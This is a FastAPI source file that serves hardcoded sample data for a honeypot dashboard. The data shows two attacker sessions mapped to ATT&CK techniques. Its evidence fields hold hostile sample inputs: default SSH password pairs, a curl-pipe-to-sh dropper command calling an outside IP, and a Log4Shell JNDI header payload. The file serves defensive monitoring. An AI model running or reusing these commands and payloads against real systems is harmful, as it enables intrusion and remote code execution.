from fastapi import APIRouter

router = APIRouter(prefix="/api/attack-journey", tags=["Attack Journey"])

@router.get("")
def get_attack_journeys():
    journeys = [
        {
            "session_id": "SES-8821",
            "attacker_ip": "198.51.100.24",
            "country": "Germany",
            "start_time": "12:10:05",
            "end_time": "12:15:42",
            "status": "active",
            "steps": [
                {
                    "id": "step-1",
                    "order": 1,
                    "phase": "Initial Connection",
                    "technique_id": "T1190",
                    "technique_name": "Exploit Public-Facing Application",
                    "timestamp": "12:10:05",
                    "description": "TCP handshake initiated on Port 22 from Hetzner VPS origin.",
                    "raw_evidence": "TCP 198.51.100.24:45210 -> 10.0.0.12:22 [SYN] Seq=0 Win=64240",
                    "honeypot": "Cowrie SSH Decoy",
                    "status": "detected"
                },
                {
                    "id": "step-2",
                    "order": 2,
                    "phase": "Reconnaissance",
                    "technique_id": "T1046",
                    "technique_name": "Network Service Discovery",
                    "timestamp": "12:10:45",
                    "description": "Banner grab probe verifying OpenSSH 8.9p1 emulation signatures.",
                    "raw_evidence": "SSH-2.0-libssh_0.9.5\\nBanner replied: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
                    "honeypot": "Cowrie SSH Decoy",
                    "status": "detected"
                },
                {
                    "id": "step-3",
                    "order": 3,
                    "phase": "Authentication Attempts",
                    "technique_id": "T1110.001",
                    "technique_name": "Password Spraying",
                    "timestamp": "12:11:30",
                    "description": "Automated brute-force loop testing 42 username/password combinations.",
                    "raw_evidence": "Auth attempts: [root:123456], [root:toor], [admin:admin123], [support:support]",
                    "honeypot": "Cowrie SSH Decoy",
                    "status": "deceived"
                },
                {
                    "id": "step-4",
                    "order": 4,
                    "phase": "Session Activity & Execution",
                    "technique_id": "T1059.004",
                    "technique_name": "Unix Shell",
                    "timestamp": "12:14:10",
                    "description": "Authenticated into virtual Cowrie pseudo-terminal shell environment.",
                    "raw_evidence": "PTY allocated. Attacker spawned: /bin/bash\\n$ uname -a\\n$ id",
                    "honeypot": "Cowrie SSH Decoy",
                    "status": "deceived"
                },
                {
                    "id": "step-5",
                    "order": 5,
                    "phase": "File Access & Dropper Attempt",
                    "technique_id": "T1105",
                    "technique_name": "Ingress Tool Transfer",
                    "timestamp": "12:15:30",
                    "description": "Attempted to execute secondary shell dropper script via curl pipe to sh.",
                    "raw_evidence": "curl -s http://198.51.100.44/m.sh | sh\\n[CONTAINED] Network outbound restricted to sandbox",
                    "honeypot": "Cowrie SSH Decoy",
                    "status": "isolated"
                }
            ]
        },
        {
            "session_id": "SES-7734",
            "attacker_ip": "203.0.113.89",
            "country": "United States",
            "start_time": "11:42:00",
            "end_time": "11:46:20",
            "status": "terminated",
            "steps": [
                {
                    "id": "step-201",
                    "order": 1,
                    "phase": "Reconnaissance Scan",
                    "technique_id": "T1595",
                    "technique_name": "Active Scanning",
                    "timestamp": "11:42:00",
                    "description": "HTTP crawler probing common web endpoints (/api/v1/auth, /login).",
                    "raw_evidence": "GET /api/v1/auth HTTP/1.1\\nUser-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)",
                    "honeypot": "Dionaea HTTP Decoy",
                    "status": "detected"
                },
                {
                    "id": "step-202",
                    "order": 2,
                    "phase": "Exploit Injection",
                    "technique_id": "T1190",
                    "technique_name": "Exploit Public-Facing Application (CVE-2021-44228)",
                    "timestamp": "11:45:10",
                    "description": "Transmitted obfuscated JNDI payload inside User-Agent and X-Forwarded-For headers.",
                    "raw_evidence": "User-Agent: ${jndi:ldap://198.51.100.44:1389/Exploit}",
                    "honeypot": "Dionaea HTTP Decoy",
                    "status": "deceived"
                },
                {
                    "id": "step-203",
                    "order": 3,
                    "phase": "Deception Response & Containment",
                    "technique_id": "T1071",
                    "technique_name": "Application Layer Protocol",
                    "timestamp": "11:46:20",
                    "description": "Simulated vulnerable response returned; canary token dropped into response body.",
                    "raw_evidence": "HTTP/1.1 200 OK\\nX-Decoy-Token: canary_tok_991823\\nLogged in SIEM",
                    "honeypot": "Dionaea HTTP Decoy",
                    "status": "isolated"
                }
            ]
        }
    ]

    return {"journeys": journeys}
